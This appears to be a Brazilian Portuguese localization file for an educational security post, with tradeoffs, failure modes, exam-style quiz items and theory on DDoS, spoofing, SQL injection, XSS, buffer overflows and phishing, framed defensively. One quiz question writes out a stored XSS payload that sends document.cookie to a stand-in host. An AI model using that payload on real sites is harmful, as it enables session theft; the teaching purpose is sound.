import type { PostDiagramTranslation } from '@/i18n/types';

export const postDiagramPtBr: PostDiagramTranslation = {
  "tradeoffs": [
    {
      "approach": "WAF na Borda vs Correção Segura no Código (SQLi / XSS)",
      "strengths": "WAF oferece proteção virtual imediata (virtual patching) para aplicações legadas enquanto o código não é corrigido.",
      "weaknesses": "Regras de WAF podem ser contornadas com encoding criativo e não substituem consultas parametrizadas nem escape contextual.",
      "bestFor": "Usar WAF como camada adicional de defesa, nunca como desculpa para concatenar SQL ou renderizar HTML sem sanitização."
    },
    {
      "approach": "Rate Limiting por IP vs Scrubbing DDoS + Anycast",
      "strengths": "Rate limiting local é barato para abusos de poucos IPs; Anycast + scrubbing absorve centenas de Gbps de botnets antes do link da empresa saturar.",
      "weaknesses": "Rate limiting no servidor de origem não resolve se o link de entrada já estiver entupido por UDP Flood.",
      "bestFor": "Rate limit na aplicação para abuso L7 e CDN/Scrubbing upstream para DDoS volumétrico."
    },
    {
      "approach": "Linguagens Memory-Safe vs Hardening de Binários (Buffer Overflow)",
      "strengths": "Linguagens como Java, Go e Rust eliminam classes inteiras de buffer overflow por verificação de limites/gestão de memória; ASLR/DEP mitigam exploração em C/C++.",
      "weaknesses": "Hardening (ASLR/Canaries) dificulta o exploit mas não elimina o bug de memória subjacente.",
      "bestFor": "Preferir linguagens memory-safe em novos serviços e compilar C/C++ com `-fstack-protector-strong`, ASLR e DEP."
    }
  ],
  "failureModes": [
    {
      "name": "ARP Spoofing Transformando Switch em Ponto de Interceptação MitM",
      "symptom": "Atacante na mesma VLAN envia respostas ARP falsas; todo o tráfego da sub-rede passa pela máquina dele antes do roteador.",
      "mitigation": "Ativar Dynamic ARP Inspection (DAI) com DHCP Snooping nos switches L2 e usar criptografia ponta a ponta (TLS/HTTPS)."
    },
    {
      "name": "SQL Injection em Endpoint de Busca Extraindo Tabela de Usuários",
      "symptom": "Parâmetro concatenado em query SQL permite `UNION SELECT` expondo hashes de senha e tokens.",
      "mitigation": "Usar exclusivamente Prepared Statements / ORM parametrizado e conta de banco com menor privilégio."
    },
    {
      "name": "Roubo de Credencial por Phishing Superando MFA Baseado em SMS/TOTP",
      "symptom": "Usuário digita senha e código TOTP em proxy reverso de phishing (AiTM), que captura o cookie de sessão válido.",
      "mitigation": "Adotar chaves FIDO2/WebAuthn (Passkeys), vinculadas criptograficamente ao domínio real."
    }
  ],
  "codeExample": {
    "title": "Prevenção Prática de SQL Injection (PreparedStatement) e XSS (Escape + CSP) em Java",
    "summary": "Compara o padrão vulnerável por concatenação com o uso seguro de PreparedStatement e Content-Security-Policy."
  },
  "quiz": {
    "atk-fgv-1": {
      "question": "Durante um teste de intrusão autorizado na rede local (LAN) de uma corretora, o pentester enviou milhares de quadros Ethernet com endereços MAC de origem aleatórios em uma única porta do switch de acesso. Após esgotar a tabela CAM do equipamento, o switch passou a replicar quadros unicast para todas as portas da VLAN, permitindo captura passiva de tráfego alheio. Esse ataque e sua respectiva contramedida são:",
      "options": [
        "IP Spoofing e BCP 38",
        "MAC Flooding e Port Security limitando a quantidade de MACs por porta",
        "DNS Cache Poisoning e DNSSEC",
        "Ping da Morte e bloqueio de ICMP Echo",
        "XSS Armazenado e Content-Security-Policy"
      ],
      "explanation": "O MAC Flooding esgota a tabela CAM (MAC address table) do switch, forçando-o a inundar tráfego como um hub; Port Security limita o número de MACs aprendidos por interface."
    },
    "atk-fgv-2": {
      "question": "Um analista de banco clicou em um link de e-mail corporativo falso (spear phishing) idêntico ao portal interno e informou usuário, senha e código TOTP de 6 dígitos em um proxy reverso controlado pelo atacante (Adversary-in-the-Middle), que capturou o cookie de sessão autenticado. Qual mecanismo de autenticação mitiga estruturalmente esse tipo de phishing por estar vinculado criptograficamente ao domínio legítimo?",
      "options": [
        "Aumento do tamanho da senha para 10 caracteres",
        "Habilitação de ICMP Echo no firewall",
        "Envio do código OTP por SMS",
        "Chave de segurança FIDO2 / WebAuthn (Passkeys)",
        "Troca do switch Layer 2 por Hub"
      ],
      "explanation": "FIDO2/WebAuthn assina o desafio incluindo a origem (RP ID / domínio) validada pelo navegador, impedindo que um domínio de phishing reutilize a resposta criptográfica."
    },
    "atk-fgv-3": {
      "question": "Em uma aplicação web bancária em Java, um campo de comentário é salvo no banco de dados e posteriormente exibido na tela de atendimento de outros operadores sem escape HTML. Um atacante inseriu `<script>fetch('https://evil.test/?c='+document.cookie)</script>`, sequestrando sessões de operadores. Esse ataque e duas defesas eficazes são:",
      "options": [
        "XSS Armazenado (Stored XSS); escape contextual na saída e cookie de sessão com flag HttpOnly + CSP",
        "SQL Injection; Prepared Statements e índice B-Tree",
        "Buffer Overflow; ASLR e Stack Canaries",
        "ARP Spoofing; Dynamic ARP Inspection e DHCP Snooping",
        "UDP Flood; Anycast e scrubbing center"
      ],
      "explanation": "Trata-se de XSS Armazenado (execução no navegador dos operadores). Escape contextual impede a interpretação como script, HttpOnly impede leitura de cookie via JS e CSP restringe origens de script."
    },
    "atk-fgv-4": {
      "question": "Um serviço crítico em C++ recebeu entrada de rede sem verificação de comprimento e sofreu sobrescrita do endereço de retorno na pilha (stack), permitindo redirecionar o fluxo de execução. Além da correção do código com verificação de limites, quais proteções de compilação/SO dificultam a exploração desse tipo de falha?",
      "options": [
        "DNSSEC e BGP RPKI",
        "SPF, DKIM e DMARC",
        "NAT, PAT e DHCP Snooping",
        "Prepared Statements e CORS",
        "ASLR (Address Space Layout Randomization), DEP/NX (pilha não executável) e Stack Canaries"
      ],
      "explanation": "ASLR randomiza endereços de memória, DEP/NX marca a stack como não executável e Stack Canaries detectam corrupção da pilha antes do retorno da função."
    },
    "atk-fgv-5": {
      "question": "Um portal governamental sofreu ataque DDoS volumétrico por amplificação DNS/NTP utilizando IP Spoofing, saturando completamente o link de entrada da instituição antes mesmo de os pacotes alcançarem o firewall local. Por que o rate limiting configurado apenas no firewall interno não resolveu o incidente?",
      "options": [
        "Porque firewalls não processam pacotes IPv4",
        "Porque DNS utiliza apenas TCP porta 80",
        "Porque o rate limiting local só atua após o tráfego já ter congestionado o enlace de acesso; a mitigação exige centro de limpeza (scrubbing) upstream / Anycast e filtragem de origem (BCP 38) na rede",
        "Porque IP Spoofing só ocorre na camada de enlace Ethernet",
        "Porque UDP não possui cabeçalho IP"
      ],
      "explanation": "Quando o volume excede a capacidade do link de entrada, descartar pacotes localmente no firewall não libera o enlace já saturado; é necessário scrubbing/Anycast upstream."
    },
    "atk-ceb-1": {
      "question": "(Inédita — Cebraspe) No ataque de Cross-Site Scripting (XSS), o código malicioso injetado é executado diretamente no servidor de banco de dados da aplicação.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Errado. O XSS executa no navegador da vítima (client-side); quem ataca o banco de dados é o SQL Injection."
    },
    "atk-ceb-2": {
      "question": "(Inédita — Cebraspe) O uso de consultas parametrizadas (Prepared Statements) constitui contramedida estrutural contra SQL Injection ao separar a estrutura do comando SQL dos dados fornecidos pelo usuário.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Certo. Com Prepared Statements, a entrada do usuário é tratada estritamente como parâmetro literal, nunca como sintaxe SQL executável."
    },
    "atk-ceb-3": {
      "question": "(Inédita — Cebraspe) O ataque ARP Spoofing explora a ausência de autenticação nativa no protocolo ARP na rede local, permitindo ao atacante associar seu endereço MAC ao IP do gateway para realizar Man-in-the-Middle.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Certo. Hosts aceitam ARP Replies gratuitos/forjados sem autenticação nativa; a mitigação em switches gerenciáveis é o Dynamic ARP Inspection (DAI)."
    },
    "atk-ceb-4": {
      "question": "(Inédita — Cebraspe) Uma vulnerabilidade Zero-Day caracteriza-se por já possuir correção oficial (patch) publicada há mais de 90 dias pelo fabricante, bastando atualizar as assinaturas do antivírus tradicional.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Errado. Zero-Day é justamente a vulnerabilidade recém-descoberta ou explorada para a qual ainda não há patch oficial nem assinatura prévia (zero dias de proteção)."
    },
    "atk-ceb-5": {
      "question": "(Inédita — Cebraspe) O ataque conhecido como Ping da Morte (Ping of Death) enviava pacotes ICMP fragmentados cuja remontagem ultrapassava o limite máximo de 65.535 bytes do datagrama IPv4.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Certo. Em pilhas TCP/IP antigas, a remontagem de fragmentos somando mais de 65.535 bytes causava estouro de buffer e travamento do sistema."
    },
    "atk-ceb-6": {
      "question": "(Inédita — Cebraspe) A principal diferença entre um ataque DoS e um DDoS reside no fato de o DDoS utilizar múltiplas origens distribuídas, frequentemente coordenadas por meio de uma botnet controlada por infraestrutura C2.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Certo. DoS parte de uma única origem; DDoS coordena múltiplas máquinas comprometidas (zumbis/botnet)."
    },
    "atk-ceb-7": {
      "question": "(Inédita — Cebraspe) O MAC Flooding tem como objetivo corromper o registro DNS autoritativo de um domínio na Internet pública.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Errado. MAC Flooding atua na camada 2 (LAN) lotando a tabela CAM do switch; o ataque que injeta registros falsos no cache DNS é o DNS Cache Poisoning."
    },
    "atk-ceb-8": {
      "question": "(Inédita — Cebraspe) A prática de Ingress Filtering (BCP 38 / uRPF) auxilia na prevenção de ataques baseados em IP Spoofing ao descartar pacotes cujo endereço IP de origem não é roteável pela interface de entrada.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Certo. BCP 38 / uRPF valida se o IP de origem é consistente com a sub-rede esperada naquela interface, barrando tráfego com origem forjada."
    },
    "atk-ceb-9": {
      "question": "[CEBRASPE] Linguagens memory-safe como Rust e Java aumentam a incidência de Buffer Overflow em comparação com C/C++ por exigirem manipulação manual direta de ponteiros sem verificação de limites.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "ERRADO. Linguagens memory-safe realizam verificação automática de limites (bounds checking) e gerenciamento seguro de memória, reduzindo drasticamente Buffer Overflows."
    },
    "atk-ceb-10": {
      "question": "(Inédita — Cebraspe) A implantação de um Web Application Firewall (WAF) na borda elimina por completo a necessidade de corrigir consultas SQL concatenadas no código-fonte da aplicação.",
      "options": [
        "Certo",
        "Errado"
      ],
      "explanation": "Errado. O WAF atua como camada compensatória (virtual patching), mas pode ser contornado por técnicas de encoding; a correção definitiva exige Prepared Statements no código."
    }
  },
  "interviewQuestions": [
    {
      "prompt": "Diferencie IP Spoofing, ARP Spoofing e DNS Poisoning quanto à camada e ao mecanismo.",
      "strongAnswerHint": "ARP Spoofing atua em L2 na LAN associando IP a MAC falso; IP Spoofing atua em L3 falsificando o IP de origem do pacote; DNS Poisoning atua na resolução de nomes (L7/UDP 53) inserindo registros falsos no cache."
    },
    {
      "prompt": "Como explicar a diferença entre SQL Injection e XSS para um desenvolvedor júnior?",
      "strongAnswerHint": "SQLi ataca o servidor/banco manipulando consultas SQL por falta de parametrização; XSS ataca o navegador do usuário executando scripts maliciosos por falta de escape/sanitização."
    }
  ],
  "furtherReadingNotes": [
    "Catálogo referência de vulnerabilidades de aplicação incluindo Injection (SQLi) e XSS.",
    "Guias práticos de prevenção segura no código."
  ],
  "theory": [
    {
      "title": "1. DoS, DDoS, Botnets, UDP Flood e Ping da Morte",
      "summary": "Ataques voltados à quebra do pilar de DISPONIBILIDADE, exaurindo banda, tabelas de estado ou CPU dos alvos.",
      "keyPoints": [
        "DoS (1 origem) vs DDoS (múltiplas origens coordenadas por uma Botnet de dispositivos comprometidos/zumbis sob comando C2).",
        "UDP Flood: envia enxurrada de datagramas UDP para portas aleatórias saturando banda e gerando ICMP Port Unreachable.",
        "Ping da Morte (Ping of Death): ataque clássico que enviava pacote ICMP fragmentado cuja remontagem excedia 65.535 bytes (limite IPv4), travando pilhas TCP/IP antigas."
      ]
    },
    {
      "title": "2. MAC Flooding, IP Spoofing, ARP Spoofing e DNS Poisoning",
      "summary": "Ataques de manipulação de endereçamento e resolução nas camadas 2, 3 e 7.",
      "keyPoints": [
        "MAC Flooding (L2): inunda o switch com milhares de MACs falsos até lotar a tabela CAM, forçando o switch a operar como Hub (Fail-Open / flooding); mitigado com Port Security.",
        "IP Spoofing (L3): falsifica o IP de origem no cabeçalho IP (comum em DDoS por amplificação/reflexão DNS/NTP); mitigado com BCP 38 (uRPF).",
        "ARP Spoofing / Poisoning (L2/L3): envia ARP Replies falsos associando o MAC do atacante ao IP do gateway, viabilizando Man-in-the-Middle (MitM) na LAN; mitigado com Dynamic ARP Inspection (DAI).",
        "DNS Poisoning (Cache Poisoning): injeta registros falsos no cache do resolvedor DNS desviando usuários para servidores maliciosos; mitigado com DNSSEC."
      ]
    },
    {
      "title": "3. Buffer Overflow, SQL Injection (SQLi) e Cross-Site Scripting (XSS)",
      "summary": "Vulnerabilidades clássicas de desenvolvimento seguro e camada de aplicação.",
      "keyPoints": [
        "Buffer Overflow: escrita além dos limites alocados na memória (stack/heap), permitindo sobrescrever endereço de retorno e executar código arbitrário; mitigado com ASLR, DEP/NX, Stack Canaries e linguagens memory-safe.",
        "SQL Injection (SQLi): entrada do usuário é concatenada diretamente em queries SQL alterando a lógica no banco; mitigado com Prepared Statements (consultas parametrizadas).",
        "XSS (Refletido, Armazenado e DOM-based): injeção de JavaScript malicioso executado no NAVEGADOR da vítima (roubo de sessão/tokens); mitigado com escape contextual e Content Security Policy (CSP)."
      ],
      "cebraspeTraps": [
        "PEGADINHA: 'No ataque XSS, o código malicioso é executado diretamente no servidor de banco de dados' -> ERRADO! XSS executa no navegador (client-side) da vítima; quem ataca o banco de dados é o SQL Injection."
      ]
    },
    {
      "title": "4. Phishing e Zero-Day Exploits",
      "summary": "Ameaças baseadas em engenharia social e exploração de falhas inéditas.",
      "keyPoints": [
        "Phishing (e Spear Phishing direcionado): engenharia social para roubar credenciais ou induzir execução de malware; mitigado com FIDO2/WebAuthn (vinculado à origem) e DMARC.",
        "Zero-Day Exploit: exploração de vulnerabilidade recém-descoberta para a qual ainda não existe patch oficial nem assinatura de antivírus (dia zero de proteção)."
      ]
    }
  ]
};
